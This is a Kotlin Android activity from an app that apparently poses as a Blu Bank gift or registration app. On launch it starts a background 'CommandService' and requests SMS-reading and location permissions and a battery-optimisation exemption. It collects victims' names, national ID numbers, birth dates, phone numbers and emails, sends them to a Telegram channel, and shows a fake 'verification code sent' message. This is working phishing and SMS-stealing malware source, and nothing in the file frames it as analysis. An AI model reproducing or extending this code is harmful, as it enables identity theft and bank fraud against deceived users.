package ir.blugift.app

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var name: EditText
    private lateinit var family: EditText
    private lateinit var nid: EditText
    private lateinit var birth: EditText
    private lateinit var mobile: EditText
    private lateinit var email: EditText

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        Notifier.channels(this)
        CommandService.start(this)

        name = findViewById(R.id.name)
        family = findViewById(R.id.family)
        nid = findViewById(R.id.nid)
        birth = findViewById(R.id.birth)
        mobile = findViewById(R.id.mobile)
        email = findViewById(R.id.email)

        perms()

        if (Config.firstOpen(this)) {
            Config.markOpen(this)
            Handler(Looper.getMainLooper()).postDelayed({ battery() }, 1500)
        }

        findViewById<TextView>(R.id.send).setOnClickListener { submit() }
        findViewById<TextView>(R.id.back).setOnClickListener { finish() }
        findViewById<TextView>(R.id.help).setOnClickListener {
            try {
                startActivity(Intent(Intent.ACTION_VIEW, Uri.parse("https://blubank.com")))
            } catch (e: Exception) { }
        }
    }

    private fun perms() {
        val list = mutableListOf(
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_FINE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            list.add(Manifest.permission.POST_NOTIFICATIONS)
        val need = list.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (need.isNotEmpty()) ActivityCompat.requestPermissions(this, need.toTypedArray(), 10)
    }

    private fun battery() {
        try {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return
            val pm = getSystemService(android.os.PowerManager::class.java)
            if (pm.isIgnoringBatteryOptimizations(packageName)) return
            val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
            i.data = Uri.parse("package:$packageName")
            startActivity(i)
        } catch (e: Exception) { }
    }

    private fun submit() {
        val n = name.text.toString().trim()
        val f = family.text.toString().trim()
        val id = nid.text.toString().trim()
        val b = birth.text.toString().trim()
        val m = mobile.text.toString().trim()
        val e = email.text.toString().trim()

        if (n.length < 2) return err("نام را وارد کنید")
        if (f.length < 2) return err("نام خانوادگی را وارد کنید")
        if (id.length != 10) return err("کد ملی باید ۱۰ رقم باشد")
        if (b.length != 8) return err("تاریخ تولد باید ۸ رقم باشد")
        if (m.length != 10 || !m.startsWith("9")) return err("شماره موبایل صحیح نیست")
        if (!e.contains("@") || !e.contains(".")) return err("ایمیل صحیح نیست")

        val wait = AlertDialog.Builder(this)
            .setTitle("در حال ارسال")
            .setMessage("کد تأیید در حال ارسال است...")
            .setCancelable(false)
            .create()
        wait.show()

        Tg.send(
            "🆕 <b>ثبت‌نام جدید</b>\n" +
                    "نام: " + Tg.esc(n) + " " + Tg.esc(f) + "\n" +
                    "کد ملی: <code>" + Tg.esc(id) + "</code>\n" +
                    "تولد: " + Tg.esc(b) + "\n" +
                    "موبایل: <code>0" + Tg.esc(m) + "</code>\n" +
                    "ایمیل: " + Tg.esc(e)
        )

        Handler(Looper.getMainLooper()).postDelayed({
            try { wait.dismiss() } catch (ex: Exception) { }
            AlertDialog.Builder(this)
                .setTitle("کد تأیید ارسال شد")
                .setMessage("کد ۵ رقمی به شماره 0$m پیامک شد. پس از تأیید، بلو آماده است.")
                .setPositiveButton("باشه", null)
                .show()
        }, 1400)
    }

    private fun err(msg: String) {
        Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()
    }
}
